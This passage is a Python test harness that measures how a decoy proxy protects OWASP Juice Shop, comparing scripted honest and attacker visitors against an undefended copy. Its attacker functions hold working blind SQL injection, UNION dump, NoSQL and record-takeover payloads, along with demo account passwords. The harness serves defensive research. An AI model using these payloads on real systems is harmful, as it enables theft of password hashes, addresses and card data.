"""
A decoy for everybody: what gets out, and what does it cost honest visitors? (semester 8)

Every request goes twice: through the proxy with `containment.own_view`, and to an untouched copy of
Juice Shop that starts from the same database. The second answer says what the application
would have shown. For an attacker that is the loot without a defence, so an attack
that does not work cannot pass for one that was stopped. For an honest visitor any difference is a cost.
The rules were fixed before the first run (docs/SEM8_PLAN.md, section 6).

    python -m tools.own_view_eval --sessions 4

Not counted as a difference: times, and ids that every copy draws at random.
"""

from __future__ import annotations

import argparse
import base64
import contextlib
import hmac
import itertools
import json
import os
import random
import re
import sqlite3
import statistics
import struct
import tempfile
import time
import urllib.parse
from collections import Counter
from concurrent.futures import ProcessPoolExecutor
from pathlib import Path
from types import SimpleNamespace

import httpx

from adf.addresses import page_of, tidy
from adf.decoy.twin import Plan, load_script
from tools import twin_eval as T
from tools import learnt_settings
from tools.twin_stack import DATABASE, DIALECT, OWN_VIEW, proxy_env, start_copy, start_proxy, two_copies, wait

DEV_SEED, FRESH_SEED = 840_000, 1_340_000
#: Shown by the site to anybody: who wrote a review, and what customers say.
_VARIES = re.compile(r"\"(?:secret|image)\":\"[^\"]*\"|(?<=-)1\d{12}(?=\.\w+)|\d{4}-\d\d-\d\d[T ]\d\d:\d\d:\d\d(?:\.\d+)?(?:Z| \+00:00)?|\"_id\":\"\w+\"|eyJ[\w-]+\.[\w-]+\.[\w-]+"
                     r"|\b[0-9a-f]{4}-[0-9a-f]{16}\b")
_DRAWN = r'"(?:_id|answer|orderConfirmation)":"([^"]+)"'
_HEX = re.compile(r"\b(?:[0-9A-F]{2}){5,}\b")


class Compared(T.Visitor):
    """One visitor who asks both, and looks at both answers with an attacker's eyes."""

    def __init__(self, proxy: str, plain: str, shop: str, facts: dict[str, str], public: dict[str, set[str]], own: set[str],
                 number: int = 0) -> None:
        super().__init__(proxy, facts, own)
        self.shop = httpx.Client(base_url=shop, timeout=20, trust_env=False)    # never by the visitor, only to look things up
        self.number, self.basket, self.answer, self.kept = number, 0, "", {}
        self.addresses = [f for f, column in facts.items() if column == "Users.email"]
        # a short number counts only where it stands alone: 13337 is also in the hexadecimal form of "a37"
        # (seen on 2026-12-29 in the invented hash of an honest newcomer)
        self.pattern = re.compile("|".join(rf"(?<!\w){f}(?!\w)" if f.isdigit() and len(f) < 8 else re.escape(f)
                                           for f in sorted(facts, key=len, reverse=True)))
        self.public = public                    # to be expected on the public pages, and only there
        self.plain = httpx.Client(base_url=plain, timeout=20, trust_env=False)
        self.pairs: dict[str, str] = {}         # an id drawn here -> the one drawn there
        self.log: list[dict] = []
        self.before = lambda: None              # called before every request

    def foreign(self, path: str, text: str) -> set[str]:
        for h in _HEX.findall(text):
            text += "\n" + bytes.fromhex(h).decode("utf-8", "replace")
        found = set(self.pattern.findall(text)) - self.own
        # an address with its vowels starred, as this shop writes it on orders, still names somebody
        found |= {f for f in self.addresses if f not in self.own and re.sub("[aeiou]", "*", f, flags=re.I) in text}
        found -= getattr(self, "typed_here", set())
        shown = {page_of(page): values for page, values in self.public.items()}
        return found - shown.get("reviews" if tidy(path).endswith("/reviews") else page_of(path), set())

    def __call__(self, method: str, path: str, *, there: dict | None = None, **kw) -> httpx.Response:
        """`there`: what to send to the undefended shop, when that has drawn something else."""
        self.before()
        r = self.http.request(method, path, **kw)
        other = {k: v if k == "files" else json.loads(self._there(json.dumps(v))) for k, v in (kw if there is None else there).items()}
        p = self.beside = self.plain.request(method, self._there(path), **other)
        for mine, theirs in zip(re.findall(_DRAWN, r.text), re.findall(_DRAWN, p.text), strict=False):
            if any(x in path for x in ("captcha", "reviews", "checkout")):
                self.pairs[mine] = theirs
        for name in ("token",):
            found = re.search(rf'"{name}":"(eyJ[^"]+)"', p.text)
            if found and method == "POST":
                self.plain.headers["Authorization"] = f"Bearer {found[1]}"
                self.plain.cookies.set("token", found[1])
        self.answer = r.text
        same = r.status_code == p.status_code and _content(r) == _content(p)
        self.log.append({"method": method, "path": re.sub(r"/\d+", "/N", path), "same": same, "status": [r.status_code, p.status_code],
                         "foreign": sorted(self.foreign(path, r.text)), "foreign_plain": sorted(self.foreign(path, p.text)),
                         "ms": r.elapsed.total_seconds() * 1000,
                         "where": None if same else _first_difference(r.text, p.text)})
        return r

    def _there(self, text: str) -> str:
        for mine, theirs in self.pairs.items():
            text = re.sub(rf'(?<![\w]){re.escape(mine)}(?![\w])', theirs, text) if len(mine) > 8 else text.replace(f'"captcha": "{mine}"', f'"captcha": "{theirs}"')
        return text

    def login(self, email: str, password: str) -> bool:
        ok = super().login(email, password)
        found = re.search(r'"bid":(\d+)', self.answer)
        self.basket = int(found[1]) if ok and found else 0
        return ok

    def signs_out(self) -> None:
        for c in (self.http, self.plain):
            c.headers.pop("Authorization", None)
            c.cookies.delete("token") if "token" in c.cookies else None

    def accepted(self, email: str, password: str) -> bool:
        return self.shop.post("/rest/user/login", json={"email": email, "password": password}).status_code == 200

    def told(self, what: str, true: bool) -> None:
        """Something the visitor now believes, looked up in the real application behind the proxy."""
        self.kept[what] = true

    def close(self) -> None:
        self.http.close(), self.plain.close(), self.shop.close()


def _content(r: httpx.Response):
    text = _VARIES.sub("*", r.text)
    if "captcha" in str(r.request.url):
        return sorted(r.json()) if r.status_code == 200 else text
    try:
        return json.loads(text)
    except ValueError:
        return text


def _first_difference(a: str, b: str) -> str:
    a, b = _VARIES.sub("*", a), _VARIES.sub("*", b)
    k = next((i for i, (x, y) in enumerate(zip(a, b, strict=False)) if x != y), min(len(a), len(b)))
    return f"{a[max(0, k - 40):k + 30]!r} instead of {b[max(0, k - 40):k + 30]!r}"


# -- more attackers: nothing in their answers looks private ------------------

def blind(v: Compared, rng: random.Random) -> None:
    """Reads the start of a password hash one yes/no question at a time."""
    known, user = "", rng.randint(1, 6)
    for k in range(1, 6):
        lo, hi = 0, 15
        while lo < hi:
            mid = (lo + hi) // 2
            q = (f"apple%')) AND instr('0123456789abcdef',substr((SELECT password FROM Users WHERE id={user}),{k},1))"
                 f"-1>{mid}--")
            lo, hi = (mid + 1, hi) if v("GET", T.SEARCH, params={"q": q}).json()["data"] else (lo, mid)
        known += "0123456789abcdef"[lo]
    v.learned = (user, known)


def blind_login(v: Compared, rng: random.Random) -> None:
    """The same through the login, which answers 200 or 401."""
    known, user = "", rng.randint(1, 6)
    for k in range(1, 6):
        lo, hi = 0, 15
        while lo < hi:
            mid = (lo + hi) // 2
            email = f"' OR id={user} AND instr('0123456789abcdef',substr(password,{k},1))-1>{mid}--"
            yes = v("POST", "/rest/user/login", json={"email": email, "password": "x"}).status_code == 200
            lo, hi = (mid + 1, hi) if yes else (lo, mid)
        known += "0123456789abcdef"[lo]
    v.learned = (user, known)


def encoded_dump(v: Compared, rng: random.Random) -> None:
    """Asks for everything in hexadecimal, which no list of known values recognises."""
    for table, cols in (("Users", "id,hex(email),hex(password)"), ("Addresses", "id,hex(fullName),hex(streetAddress)")):
        v("GET", T.SEARCH, params={"q": T._union(table, cols, rng)})


def baskets_only(v: Compared, rng: random.Random) -> None:
    v.login(*T.ATTACKER[:2])
    for i in rng.sample(range(1, 6), 5):
        v("GET", f"/rest/basket/{i}")


def guesser(v: Compared, rng: random.Random) -> None:
    """Knows some real addresses, types them wherever that might make them come out true, and looks who they are."""
    guesses = ["admin@juice-sh.op", "bender@juice-sh.op", "ciso@juice-sh.op", "support@juice-sh.op"]
    v.typed_here, v.echoed = set(guesses), []
    v.login("demo", "demo")         # an account of its own: what it typed is true for it from then on
    for g in guesses:
        v("GET", "/rest/user/security-question", params={"email": g})
        r = v("POST", "/api/Addresss", json={"country": g, "fullName": g, "mobileNum": 9812312399, "zipCode": "1", "streetAddress": g,
                                             "city": g, "state": g})
        v.echoed.append(r.text.count(g) == 5)
        v("POST", "/rest/user/reset-password", json={"email": g, "answer": "?", "new": "guess-1", "repeat": "guess-1"})
    v.dumped = [v("GET", T.SEARCH, params={"q": T._union("Users", "id,email,password,role", rng)}).text]
    v("GET", "/api/Users")
    # a limit, counted and not hidden: the twin puts the guess together itself, so the proxy cannot see it coming
    asked = [(g, v("GET", T.SEARCH, params={"q": T._union("Users WHERE id=1", f"1,'{g[:3]}'||'{g[3:]}'", rng)})) for g in guesses]
    v.built = [g in r.text for g, r in asked if r.status_code == 200]


def writes_for_loot(v: Compared, rng: random.Random) -> None:
    """Reads through requests that change something: the answer to a change shows what was changed."""
    v.login(*T.ATTACKER[:2])
    v("PATCH", "/rest/products/reviews", json={"id": {"$ne": -1}, "message": "x"})
    v("PUT", "/api/Addresss/1", json={"UserId": T.ATTACKER[2]})
    v("PUT", "/api/Cards/1", json={"UserId": T.ATTACKER[2]})
    for path in ("/api/Addresss/1", "/api/Cards/1", "/api/Addresss", "/api/Cards", "/rest/basket/1"):
        v("GET", path)
    v("POST", "/rest/user/data-export", json={"format": "1"})


def after_newcomer(v: Compared, rng: random.Random) -> None:
    """Dumps the accounts and addresses after somebody new has joined (`newcomer`, below)."""
    for table, cols in (("Users", "id,email,password,role"), ("Addresses", "id,fullName,streetAddress,mobileNum"),
                        ("Cards", "id,fullName,cardNum,expYear"), ("SecurityAnswers", "id,answer,UserId")):
        v("GET", T.SEARCH, params={"q": T._union(table, cols, rng)})


# -- more honest visitors ----------------------------------------------------

def feedback_reader(v: Compared, rng: random.Random) -> None:
    for path in ("/api/Feedbacks", "/api/Products/1", "/rest/products/1/reviews", "/rest/languages"):
        v("GET", path)


def full_shop(v: Compared, rng: random.Random) -> None:
    v.login(*T.HONEST[:2])
    v("GET", "/rest/user/whoami")
    v("GET", f"/rest/basket/{T.HONEST[2]}")
    added = v("POST", "/api/BasketItems", json={"ProductId": rng.randint(10, 40), "BasketId": str(T.HONEST[2]), "quantity": 1})
    if added.status_code == 200:
        item = added.json()["data"]["id"]
        v("PUT", f"/api/BasketItems/{item}", json={"quantity": 2})
        v("GET", f"/rest/basket/{T.HONEST[2]}")
        v("DELETE", f"/api/BasketItems/{item}")
    for path in (f"/rest/basket/{T.HONEST[2]}", "/rest/order-history", "/api/Quantitys", "/api/Deliverys"):
        v("GET", path)


def leaves_feedback(v: Compared, rng: random.Random) -> None:
    captcha = v("GET", "/rest/captcha").json()
    v("POST", "/api/Feedbacks", json={"captchaId": captcha["captchaId"], "captcha": captcha["answer"], "rating": rng.randint(3, 5),
                                      "comment": f"Lovely shop, order {rng.randint(1000, 9999)} came on time (anonymous)"})


def newcomer(v: Compared, rng: random.Random) -> None:
    n = rng.randint(10_000, 99_999)
    email, name, street, phone, card, pet = f"noor{n}@mail.test", f"Noor Newcomer{n}", f"{n} Unseen Road", f"98{n}123", f"510510510{n}00", f"Whiskers{n}"
    v.typed = {email, name, street, phone, card, pet}
    user = v("POST", "/api/Users", json={"email": email, "password": f"pw-{n}-pw", "passwordRepeat": f"pw-{n}-pw",
                                         "securityQuestion": {"id": 1, "question": "?"}, "securityAnswer": pet}).json()["data"]["id"]
    v("POST", "/api/SecurityAnswers", json={"UserId": user, "answer": pet, "SecurityQuestionId": 1})
    v.login(email, f"pw-{n}-pw")
    v("GET", "/rest/user/whoami")
    v("POST", "/api/Addresss", json={"country": "India", "fullName": name, "mobileNum": int(phone), "zipCode": "560001",
                                     "streetAddress": street, "city": "Bengaluru", "state": "KA"})
    v("POST", "/api/Cards", json={"fullName": name, "cardNum": int(card), "expMonth": 5, "expYear": 2085})
    for path in ("/api/Addresss", "/api/Cards"):
        v("GET", path)
    v("PUT", "/rest/products/3/reviews", json={"message": f"Tasty, bought {n % 90 + 10}", "author": email})
    v("GET", "/rest/products/3/reviews")


# -- everyday business: the second set (docs/SEM8_PLAN.md) --------------------

#: Demo accounts Juice Shop documents. Each changes its password once per set of copies.
_CHANGERS = [("mc.safesearch@juice-sh.op", "Mr. N00dles"), ("amy@juice-sh.op", "K1f....................."),
             ("uvogin@juice-sh.op", "muda-muda > ora-ora"), ("basil@juice-sh.op", "my little nest of vipers")]
_FORGETFUL = [("bjoern@owasp.org", "Zaya"), ("morty@juice-sh.op", "5N0wb41L"), ("stan@juice-sh.op", "Used Ship Emporium"),
              ("support@juice-sh.op", "SC OLEA SRL")]


def _joins(v: Compared, rng: random.Random) -> tuple[str, str]:
    """Whoever finds the address taken takes another one: two visitors of one day drew the same on seed 1_590_000, and the second had no account."""
    for _ in range(5):
        email, password = f"kim{rng.randint(10_000, 99_999)}@mail.test", f"pw-{rng.randint(10_000, 99_999)}"
        answer = v("POST", "/api/Users", json={"email": email, "password": password, "passwordRepeat": password,
                                               "securityQuestion": {"id": 1, "question": "?"}, "securityAnswer": "Rex the dog"})
        if "must be unique" not in answer.text:
            break
    return email, password


def front_page(v: Compared, rng: random.Random) -> None:
    for path in ("/", "/rest/admin/application-configuration", "/api/Challenges/?name=Score%20Board", "/rest/languages",
                 "/assets/i18n/en.json", "/rest/products/search?q=", "/api/Quantitys", "/rest/user/whoami", "/api/SecurityQuestions"):
        v("GET", path)


def buyer(v: Compared, rng: random.Random) -> None:
    v.login(*_joins(v, rng))
    name = f"Kim Buyer{rng.randint(100, 999)}"
    home = v("POST", "/api/Addresss", json={"country": "India", "fullName": name, "mobileNum": 9812312312, "zipCode": "560001",
                                            "streetAddress": "12 Quiet Lane", "city": "Mysuru", "state": "KA"}).json()["data"]["id"]
    card = v("POST", "/api/Cards", json={"fullName": name, "cardNum": 4111111111111111, "expMonth": 5, "expYear": 2085}).json()["data"]["id"]
    basket = v.basket
    for product in rng.sample(range(1, 10), 2):
        v("POST", "/api/BasketItems", json={"ProductId": product, "BasketId": str(basket), "quantity": 1})
    v("GET", f"/rest/basket/{basket}")
    v("GET", f"/api/Addresss/{home}")
    v("GET", "/api/Deliverys/1")
    placed = v("POST", f"/rest/basket/{basket}/checkout", json={"couponData": "bnVsbA==", "orderDetails": {
        "paymentId": str(card), "addressId": str(home), "deliveryMethodId": "1"}})
    number = placed.json().get("orderConfirmation", "") if placed.status_code == 200 else ""
    v("GET", f"/rest/track-order/{number}")
    v("GET", "/rest/order-history")
    v("GET", f"/rest/basket/{basket}")
    v.told("the shop knows this order number", bool(number) and "totalPrice" in v.shop.get(f"/rest/track-order/{number}").text)


def changes_password(v: Compared, rng: random.Random) -> None:
    email, old = _CHANGERS[v.number % len(_CHANGERS)]
    new = f"new+pass {rng.randint(1000, 9999)}&"
    v.login(email, old)
    changed = v("GET", "/rest/user/change-password", params={"current": old, "new": new, "repeat": new})
    v.told("the new password works in the shop", changed.status_code == 200 and v.accepted(email, new))
    v.signs_out()
    v.login(email, new)
    v("GET", "/rest/user/whoami")


def forgot_password(v: Compared, rng: random.Random) -> None:
    email, answer = _FORGETFUL[v.number % len(_FORGETFUL)]
    new = f"forgot-{rng.randint(1000, 9999)}"
    v("GET", "/rest/user/security-question", params={"email": email})
    done = v("POST", "/rest/user/reset-password", json={"email": email, "answer": answer, "new": new, "repeat": new})
    v.told("the new password works in the shop", done.status_code == 200 and v.accepted(email, new))
    v.login(email, new)
    v("GET", "/rest/user/whoami")


def fills_wallet(v: Compared, rng: random.Random) -> None:
    v.login(*T.HONEST[:2])
    v("GET", "/rest/wallet/balance")
    cards = v("GET", "/api/Cards").json()["data"]
    v("PUT", "/rest/wallet/balance", json={"balance": rng.randint(10, 90), "paymentId": cards[0]["id"]})
    v("GET", "/rest/wallet/balance")


def reviewer(v: Compared, rng: random.Random) -> None:
    v.login(*_joins(v, rng))
    product = rng.randint(20, 30)
    v("PUT", f"/rest/products/{product}/reviews", json={"message": "Good value", "author": "Anonymous"})
    mine = v("GET", f"/rest/products/{product}/reviews").json()["data"][-1]["_id"]
    v("PATCH", "/rest/products/reviews", json={"id": mine, "message": "Good value, second order"})
    v("GET", f"/rest/products/{product}/reviews")
    other = v("GET", "/rest/products/1/reviews").json()["data"][0]["_id"]
    v("POST", "/rest/products/reviews", json={"id": other})
    v("GET", "/rest/products/1/reviews")


def edits_profile(v: Compared, rng: random.Random) -> None:
    v.login(*_joins(v, rng))
    name = f"kim the {rng.randint(100, 999)}th"
    v("GET", "/profile")
    v("POST", "/profile", data={"username": name})
    v("GET", "/profile")
    v("GET", "/rest/user/whoami")
    v("POST", "/api/BasketItems", json={"ProductId": 5, "BasketId": str(v.basket), "quantity": 1})
    v("GET", f"/rest/basket/{v.basket}")


# -- a third set, of what nobody above has used. Written after the second was repaired and committed before
#    it was run: its first result is the one that says how own view does on an application nobody tuned it for --

_PNG = bytes.fromhex("89504e470d0a1a0a0000000d4948445200000001000000010806000000" "1f15c4890000000d49444154789c6360f8cfc0f01f00050001ff56c7"
                     "2f0d0000000049454e44ae426082")


def _one_time(secret: str) -> str:
    """The six digits an authenticator app shows now (RFC 6238)."""
    key = base64.b32decode(secret + "=" * (-len(secret) % 8))
    d = hmac.new(key, struct.pack(">Q", int(time.time()) // 30), "sha1").digest()
    return f"{(int.from_bytes(d[d[-1] & 15:][:4], 'big') & 0x7FFFFFFF) % 1_000_000:06}"


def _moves_in(v: Compared, name: str) -> int:
    return v("POST", "/api/Addresss", json={"country": "India", "fullName": name, "mobileNum": 9812312312, "zipCode": "560001",
                                            "streetAddress": "12 Quiet Lane", "city": "Mysuru", "state": "KA"}).json()["data"]["id"]


def looks_around(v: Compared, rng: random.Random) -> None:
    for path in ("/robots.txt", "/ftp/legal.md", "/rest/country-mapping", "/api/Hints", "/rest/tags", "/api/Deliverys",
                 "/rest/memories", "/rest/web3/nftUnlocked", "/promotion", "/rest/deluxe-membership",
                 "/assets/public/images/products/apple_juice.jpg", "/redirect?to=https://github.com/juice-shop/juice-shop"):
        v("GET", path)


def photo_wall(v: Compared, rng: random.Random) -> None:
    v.login(*_joins(v, rng))
    v("GET", "/rest/memories")
    v("POST", "/rest/memories", files={"image": ("tea.png", _PNG, "image/png")}, data={"caption": f"Tea number {rng.randint(100, 999)}"})
    v("GET", "/rest/memories")


def second_factor(v: Compared, rng: random.Random) -> None:
    email, password = _joins(v, rng)
    v.login(email, password)
    here, beside = v("GET", "/rest/2fa/status").json(), v.beside.json()
    v("POST", "/rest/2fa/setup", **({"json": {"password": password, "setupToken": here["setupToken"], "initialToken": _one_time(here["secret"])}}),
      there={"json": {"password": password, "setupToken": beside["setupToken"], "initialToken": _one_time(beside["secret"])}})
    v("GET", "/rest/2fa/status")
    v.signs_out()
    # not v.login: the answer is not a session yet
    first = v("POST", "/rest/user/login", json={"email": email, "password": password}).json()
    beside_first = v.beside.json()
    r = v("POST", "/rest/2fa/verify", json={"tmpToken": first.get("data", {}).get("tmpToken", ""), "totpToken": _one_time(here["secret"])},
          there={"json": {"tmpToken": beside_first.get("data", {}).get("tmpToken", ""), "totpToken": _one_time(beside["secret"])}})
    token = r.json().get("authentication", {}).get("token", "") if r.status_code == 200 and r.content else ""
    v.told("signed in with the second factor", bool(token))
    if token:
        v.http.headers["Authorization"] = f"Bearer {token}"
    v("GET", "/rest/user/whoami", cookies={"token": token}, there={"cookies": {"token": v.plain.cookies.get("token", "")}})
    v("GET", "/api/Addresss")


def becomes_deluxe(v: Compared, rng: random.Random) -> None:
    v.login(*_joins(v, rng))
    card = v("POST", "/api/Cards", json={"fullName": f"Kim Deluxe{rng.randint(100, 999)}", "cardNum": 4111111111111111,
                                         "expMonth": 5, "expYear": 2085}).json()["data"]["id"]
    v("GET", "/rest/deluxe-membership")
    r = v("POST", "/rest/deluxe-membership", json={"paymentMode": "card", "paymentId": card})
    token = r.json().get("data", {}).get("token", "") if r.status_code == 200 else ""
    v.told("a member now", bool(token))
    if token:
        v.http.headers["Authorization"] = f"Bearer {token}"
        v.http.cookies.set("token", token)
    v("GET", "/rest/deluxe-membership")
    v("GET", "/rest/user/whoami")
    v("POST", "/api/BasketItems", json={"ProductId": 6, "BasketId": str(v.basket), "quantity": 1})
    v("GET", f"/rest/basket/{v.basket}")


def complains(v: Compared, rng: random.Random) -> None:
    v.login(*_joins(v, rng))
    me = v("GET", "/rest/user/whoami").json()["user"].get("id")
    v("POST", "/file-upload", files={"file": ("bill.pdf", b"%PDF-1.4 a bill", "application/pdf")})
    v("POST", "/api/Complaints", json={"UserId": me, "message": f"Bottle {rng.randint(100, 999)} came open", "file": "bill.pdf"})


def recycles(v: Compared, rng: random.Random) -> None:
    v.login(*_joins(v, rng))
    me, home = v("GET", "/rest/user/whoami").json()["user"].get("id"), _moves_in(v, f"Kim Green{rng.randint(100, 999)}")
    v("GET", "/api/Addresss")
    v("POST", "/api/Recycles", json={"UserId": me, "AddressId": home, "quantity": rng.randint(10, 99), "isPickup": True, "date": "2027-02-01T00:00:00.000Z"})


def moves_house(v: Compared, rng: random.Random) -> None:
    email, password = _joins(v, rng)
    v.login(email, password)
    name = f"Kim Mover{rng.randint(100, 999)}"
    home = _moves_in(v, name)
    v("PUT", f"/api/Addresss/{home}", json={"country": "India", "fullName": name, "mobileNum": 9812312312, "zipCode": "570001",
                                            "streetAddress": "7 Louder Road", "city": "Mysuru", "state": "KA"})
    v("GET", f"/api/Addresss/{home}")
    _moves_in(v, name)
    v("DELETE", f"/api/Addresss/{home}")
    v("GET", "/api/Addresss")
    card = v("POST", "/api/Cards", json={"fullName": name, "cardNum": 5555555555554444, "expMonth": 1, "expYear": 2090}).json()["data"]["id"]
    v("GET", "/api/Cards")
    v("DELETE", f"/api/Cards/{card}")
    v("GET", "/api/Cards")
    token = v.shop.post("/rest/user/login", json={"email": email, "password": password}).json()["authentication"]["token"]
    kept = v.shop.get("/api/Addresss", headers={"Authorization": f"Bearer {token}"}).json()["data"]
    v.told("the shop has the second address only", [(a["fullName"], a["zipCode"]) for a in kept] == [(name, "560001")])


def exports_data(v: Compared, rng: random.Random) -> None:
    v.login(*_joins(v, rng))
    v("PUT", f"/rest/products/{rng.randint(31, 40)}/reviews", json={"message": "Would buy again", "author": "Anonymous"})
    here, beside = v("GET", "/rest/image-captcha").json(), v.beside.json()
    v("POST", "/rest/user/data-export", json={"answer": here.get("answer", ""), "format": "1"},
      there={"json": {"answer": beside.get("answer", ""), "format": "1"}})


def uses_coupon(v: Compared, rng: random.Random) -> None:
    v.login(*_joins(v, rng))
    v("POST", "/api/BasketItems", json={"ProductId": 1, "BasketId": str(v.basket), "quantity": 2})
    code = base64.b85encode(f"{time.strftime('%b%y').upper()}-10".encode()).decode().translate(str.maketrans(
        "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz!#$%&()*+-;<=>?@^_`{|}~",
        "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ.-:+=^!/*?&<>()[]{}@%$#"))
    v("PUT", f"/rest/basket/{v.basket}/coupon/{urllib.parse.quote(code, safe='')}")
    v("PUT", f"/rest/basket/{v.basket}/coupon/wrongcode")
    v("GET", f"/rest/basket/{v.basket}")


def profile_picture(v: Compared, rng: random.Random) -> None:
    v.login(*_joins(v, rng))
    v("POST", "/profile/image/file", files={"file": ("me.png", _PNG, "image/png")})
    v("GET", "/profile")
    v("GET", "/rest/user/whoami")


UNSEEN = {f.__name__: f for f in (looks_around, photo_wall, second_factor, becomes_deluxe, complains, recycles, moves_house, exports_data,
                                  uses_coupon, profile_picture)}
EVERYDAY = {f.__name__: f for f in (front_page, buyer, changes_password, forgot_password, fills_wallet, reviewer, edits_profile)}
ATTACKS = {**T.ATTACKS, **{f.__name__: f for f in (blind, blind_login, encoded_dump, baskets_only,
                                                      guesser, writes_for_loot)}}
BENIGN = {**T.BENIGN, **{f.__name__: f for f in (feedback_reader, full_shop, leaves_feedback, newcomer)}, **EVERYDAY, **UNSEEN}


def stored_differently(a: Path, b: Path, plan: Plan) -> dict[str, list]:
    """Tables whose rows differ between two databases, times aside: did what honest visitors wrote
    arrive in the real application as it would have without us?"""
    out = {}
    one, two = sqlite3.connect(a), sqlite3.connect(b)
    for t in plan.tables.values():
        cols = ", ".join(f'"{c}"' for c in t.columns if not re.search(r"At$|time|login", c, re.I))
        rows = [set(c.execute(f'SELECT {cols} FROM "{t.name}"').fetchall()) for c in (one, two)]
        if rows[0] != rows[1]:
            out[t.name] = [sorted(map(str, rows[0] - rows[1]))[:3], sorted(map(str, rows[1] - rows[0]))[:3]]
    one.close(), two.close()
    return out


def public_values(address: str, facts: dict[str, str]) -> dict[str, set[str]]:
    """Page -> the private values of `facts` that this shop shows to everybody there. "reviews" stands for all pages with reviews."""
    with httpx.Client(base_url=address, trust_env=False) as shop:
        text = "".join(shop.get(p).text for p in ("/api/Feedbacks", *(f"/rest/products/{i}/reviews" for i in range(1, 50))))
        said = {f for f in facts if f in text and facts[f] not in ("Users.password", "Cards.cardNum")}
        # the photo wall shows a picture, its caption and a name; that it also sends addresses and hashes is a leak
        wall = {str(x) for m in shop.get("/rest/memories").json()["data"] for x in (m["caption"], m["imagePath"], m["User"]["username"])}
    return {"/api/Feedbacks": said, "reviews": said, "/rest/memories": wall}


@contextlib.contextmanager
def stack(port: int, own_view: bool = True, moves: bool = True, app: str = "adf.proxy:app", extra: dict[str, str] | None = None):
    """The proxy on `port` + 3 with its copies, and the untouched copy on `port` + 2, from the same database."""
    start = time.time()
    plain = start_copy(f"adf-ownview-{port}-plain", port + 2)       # first, so that all three start at once
    try:
        with tempfile.TemporaryDirectory() as d, tempfile.TemporaryDirectory() as logs, \
                two_copies(Path(d), port, name=f"adf-ownview-{port}", view_port=port + 4) as (copies, plan):
            folder = Path(d)
            wait(f"http://127.0.0.1:{port + 2}/rest/products/search?q=")
            (folder / "same.sql").write_text(load_script(folder / "source.sqlite", Plan.load(folder / "plan.json")), encoding="utf-8")
            plain.load(folder / "same.sql")
            facts, own = T.facts_of(folder, plan)
            public = public_values(f"http://127.0.0.1:{port + 2}", facts)
            env = proxy_env(folder, port, port + 3, ADF_LOGGING__LOG_DIR=logs, ADF_LOGGING__LABEL_DIR=logs,
                            ADF_BAIT__ENABLED="false", ADF_CONTAINMENT__OWN_VIEW=str(own_view).lower(),
                            ADF_CONTAINMENT__OWN_VIEW_MOVES_SUSPECTS=str(moves).lower(),
                            ADF_DECOY__VIEW_UPSTREAM=f"http://127.0.0.1:{port + 4}", **(extra or {}))
            env = learnt_settings.settings(env, DIALECT, OWN_VIEW, live=getattr(copies[0], "app", Path()) / DATABASE)
            s = SimpleNamespace(folder=folder, logs=Path(logs), copies=copies, plain=plain, plan=plan, facts=facts, own=own,
                                public=public, process=start_proxy(env, app), proxy=f"http://127.0.0.1:{port + 3}",
                                beside=f"http://127.0.0.1:{port + 2}", shop=f"http://127.0.0.1:{port}")

            def restart() -> None:
                """The copies go on; the proxy starts from what it wrote down."""
                s.process.terminate()
                s.process.wait(10)
                s.process = start_proxy(env, app)
            s.restart = restart
            print(f"copies up after {time.time() - start:.0f}s", flush=True)
            try:
                yield s
            finally:
                s.process.terminate()
                s.process.wait(10)
    finally:
        plain.stop()


def decided(s: SimpleNamespace) -> tuple[dict[str, set[str]], Counter]:
    """Stops the proxy. What it did in each session, and its notes."""
    s.process.terminate()
    s.process.wait(10)
    actions: dict[str, set[str]] = {}
    notes: Counter = Counter()
    for f in s.logs.glob("proxy.*.jsonl"):
        for line in f.open(encoding="utf-8"):
            r = json.loads(line)
            actions.setdefault(r["session"]["session_id"], set()).add(r["decision"]["action"])
            notes[r["run"]["notes"]] += 1
    return actions, notes


def run(first: int, sessions: int, seed: int, port: int, own_view: bool = True, only: str | None = None,
        moves: bool = True, unseen_only: bool = False, restart_every: int = 0,
        app: str = "adf.proxy:app") -> dict:
    rows: list[dict] = []
    asked = itertools.count(1)
    with stack(port, own_view, moves, app) as s:
        conn = sqlite3.connect(s.folder / "source.sqlite")
        stored = dict(conn.execute("SELECT id, password FROM Users"))
        invented = dict(sqlite3.connect(s.folder / "twin.sqlite").execute("SELECT id, password FROM Users"))
        began = time.time()

        def session(stream: str, kind: str, act, i: int, facts=s.facts) -> Compared:
            v = Compared(s.proxy, s.beside, s.shop, facts,
                         s.public, s.own[17 if kind == "guesser" else T.ATTACKER[2] if stream == "attack" else T.HONEST[2]], i)
            if restart_every:
                v.before = lambda: s.restart() if next(asked) % restart_every == 0 else None
            v("GET", "/rest/admin/application-version")
            act(v, random.Random(f"{seed}:{kind}:{i}"))
            row = {"stream": stream, "kind": kind, "requests": v.log, "kept": v.kept, "sid": v.http.cookies.get("adf_sid")}
            if hasattr(v, "dumped"):        # did the dump show, in a stranger's row, what was only typed?
                row["guesses"] = sum(g in text for text in v.dumped for g in v.typed_here)
                row["kept"] = {"what was typed came back as typed": all(v.echoed),
                               "and also when the database put it together": len(v.built) == 4 and all(v.built)}
            if hasattr(v, "learned"):
                w = Compared(s.beside, s.beside, s.beside, facts, s.public, set())      # the same attack with nothing in its way
                act(w, random.Random(f"{seed}:{kind}:{i}"))
                w.close()
                for name, (user, got) in (("read", v.learned), ("read_undefended", w.learned)):
                    row[name] = ("real" if stored[user].startswith(got) else
                                 "invented" if invented[user].startswith(got) else "neither")
            rows.append(row)
            v.close()
            return v
        typed: dict[str, str] = {}
        differently: dict[str, list] = {}
        for stream, kinds in (("benign", {} if only == "attack" else UNSEEN if unseen_only else BENIGN), ("attack", {} if only == "benign" else ATTACKS)):
            if stream == "attack":
                s.copies[0].save_database(s.folder / "real.after"), s.plain.save_database(s.folder / "plain.after")
                differently = stored_differently(s.folder / "real.after", s.folder / "plain.after", s.plan)
            for i in range(first, first + sessions):
                for kind, act in kinds.items():
                    v = session(stream, kind, act, i)
                    typed |= {t: "typed later" for t in getattr(v, "typed", ())}
        for i in range(first, first + (0 if only == "benign" else sessions)):
            session("attack", "after_newcomer", after_newcomer, i, facts={**s.facts, **typed})
        print(f"visitors took {time.time() - began:.0f}s", flush=True)
        actions, notes = decided(s)
        for r in rows:
            r["diverted"] = "divert" in actions.get(r.pop("sid"), ())
        return {"rows": rows, "stored_differently": differently, "notes": dict(notes)}


def summarise(rows: list[dict]) -> dict:
